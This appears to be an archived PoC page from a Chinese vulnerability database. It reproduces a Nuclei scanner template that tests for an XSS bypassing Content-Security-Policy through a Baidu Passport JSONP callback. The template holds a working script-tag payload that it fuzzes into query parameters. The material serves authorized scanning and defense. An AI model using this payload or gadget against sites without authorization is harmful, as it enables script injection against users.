---
title: 'baidu-passport-csp-bypass: Content-Security-Policy Bypass - Baidu Passport'
cve: ''
severity: 中危
type: ''
vendor: 百度
product: baidu passport
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/baidu-passport-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/Mwy4wIVLtow-bh59L0dUcaCui1IPiYW6jSodvOzly4k_UtFHB5cknC3qCKg2H6w3lpLkt_bXFsWRiuARGe33PolFpQokIsufJiGLpKzvqh4rrcrZzQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/baidu-passport-csp-bypass.yaml
- https://s4e.io/tools/baidu-passport-content-security-policy-bypass-scanner
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-baidu-passport_26655
- https://cve.imfht.com/poc_detail/f944d218feb4d3ae30230c55adcd4a5c31fc7573
---

# baidu-passport-csp-bypass: Content-Security-Policy Bypass - Baidu Passport

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Mwy4wIVLtow-bh59L0dUcaCui1IPiYW6jSodvOzly4k_UtFHB5cknC3qCKg2H6w3lpLkt_bXFsWRiuARGe33PolFpQokIsufJiGLpKzvqh4rrcrZzQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：baidu passport
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: baidu-passport-csp-bypass

info:
  name: Content-Security-Policy Bypass - Baidu Passport
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,baidu-passport,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "baidu.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: baidu_passport_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://passport.baidu.com/channel/unicast?callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "baidu_passport_csp_xss == true"
# digest: 4a0a0047304502210085fc7f128fd78d026379678ae3af3d448956a78b56603cdf207e49116e35c9fd0220100ad14abd1b65cbb7b049faef46906c010cb498416a7882f4f556ecb3ec333b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_baidu-passport-csp-bypass-content-security-policy-bypass-baidu-passport.yaml`](../../pocs/2025/2025_baidu-passport-csp-bypass-content-security-policy-bypass-baidu-passport.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/baidu-passport-csp-bypass.yaml
- https://s4e.io/tools/baidu-passport-content-security-policy-bypass-scanner
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-baidu-passport_26655
- https://cve.imfht.com/poc_detail/f944d218feb4d3ae30230c55adcd4a5c31fc7573
